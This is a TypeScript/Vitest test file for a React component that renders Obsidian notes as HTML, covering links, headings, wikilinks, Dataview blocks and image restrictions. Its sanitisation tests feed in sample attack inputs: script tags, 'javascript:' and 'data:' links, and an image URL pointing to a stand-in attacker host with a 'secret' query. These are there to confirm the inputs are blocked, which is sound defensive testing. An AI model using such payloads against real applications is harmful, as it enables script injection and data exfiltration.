import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import { fr } from '@/shared/i18n/fr';
import { NoteBody } from './NoteBody';
import { wikilinksToMarkdown } from './wikilink-markdown';

const render = (markdown: string, strictLineBreaks = false, obsidianHref?: string) =>
  renderToStaticMarkup(
    <NoteBody
      markdown={markdown}
      strictLineBreaks={strictLineBreaks}
      missingLinkTitle={fr.note.missingLink}
      dataviewText={fr.note.dataview}
      obsidianHref={obsidianHref}
    />,
  );

describe('NoteBody', () => {
  it('keeps single line breaks like Obsidian, unless strict line breaks are on', () => {
    expect(render('one\ntwo')).toContain('one<br/>');
    expect(render('one\ntwo', true)).not.toContain('<br');
  });

  it('gives headings the ids that heading links point to', () => {
    expect(render('## Mes angles morts')).toContain('<h2 id="mes-angles-morts">');
  });

  it('never renders raw HTML', () => {
    expect(render('<script>alert(1)</script>')).not.toContain('<script');
  });

  it('keeps web, mail, relative, heading and Obsidian links', () => {
    for (const url of [
      'https://example.com',
      'mailto:a@b.c',
      '/notes/K/CQRS',
      '#usage',
      'obsidian://open?vault=v&amp;file=x',
    ]) {
      expect(render(`[x](${url.replace('&amp;', '&')})`)).toContain(`href="${url}"`);
    }
  });

  it('drops the target of script and data links, whatever their case', () => {
    for (const url of ['javascript:alert(1)', 'JAVASCRIPT:alert(1)', 'data:text/html,hi']) {
      const html = render(`[x](${url})`);
      expect(html).toContain('>x</a>');
      expect(html.toLowerCase()).not.toContain('javascript');
      expect(html).not.toContain('data:');
    }
  });

  it('opens web and Obsidian links in a new tab, and links inside the app in the same tab', () => {
    expect(render('[x](https://example.com)')).toContain('target="_blank" rel="noreferrer"');
    expect(render('[x](obsidian://open?file=x)')).toContain('target="_blank"');
    expect(render('[x](/notes/K/CQRS)')).not.toContain('target=');
  });

  it('shows a wikilink to a missing note as a mark that says so, not as a link', () => {
    const markdown = wikilinksToMarkdown('See [[Ghost]].', { resolveNote: () => null, resolveAttachment: () => null });
    const html = render(markdown);
    expect(html).not.toContain('<a');
    expect(html).toContain(`title="${fr.note.missingLink.replace(/'/g, '&#x27;')}">Ghost</span>`);
    expect(html).toMatch(/<span class="[^"]+" title="[^"]+">Ghost<\/span>/);
  });

  it('shows a Dataview block as a card that says Obsidian computes it, with its query folded', () => {
    for (const language of ['dataview', 'dataviewjs']) {
      const html = render(['```' + language, 'LIST FROM "Projets"', '```'].join('\n'), false, 'obsidian://open?file=x');
      expect(html).not.toContain(`language-${language}`);
      expect(html).toContain(`aria-label="${fr.note.dataview.label}"`);
      expect(html).toContain('<code>LIST FROM &quot;Projets&quot;</code>');
      expect(html).toContain('href="obsidian://open?file=x"');
    }
  });

  it('keeps any other code block as code', () => {
    const html = render(['```js', 'const a = 1;', '```', '', '```', 'plain', '```'].join('\n'));
    expect(html).toContain('<pre><code class="language-js">const a = 1;\n</code></pre>');
    expect(html).toContain('<pre><code>plain\n</code></pre>');
    expect(html).not.toContain(fr.note.dataview.label);
  });
});

describe('NoteBody with vault images only', () => {
  const answer = (markdown: string) =>
    renderToStaticMarkup(
      <NoteBody
        markdown={markdown}
        strictLineBreaks={false}
        missingLinkTitle={fr.note.missingLink}
        dataviewText={fr.note.dataview}
        imagesFromVaultOnly
      />,
    );

  it('shows the alt text instead of an image from anywhere else, so loading it cannot leak anything', () => {
    for (const src of [
      'https://attacker.example/?d=secret',
      '//attacker.example/x.png',
      'http://127.0.0.1:9/x.png',
      '/notes/x',
    ]) {
      const html = answer(`![leaked](${src})`);
      expect(html).not.toContain('<img');
      expect(html).not.toContain('attacker');
      expect(html).toContain('leaked');
    }
  });

  it('still shows the vault attachments the app serves', () => {
    expect(answer('![d](</api/vault-file?path=Images%2Fdiagram.png>)')).toContain(
      '<img src="/api/vault-file?path=Images%2Fdiagram.png"',
    );
  });

  it('leaves remote images of notes alone by default', () => {
    expect(render('![r](https://example.com/r.png)')).toContain('<img src="https://example.com/r.png"');
  });
});
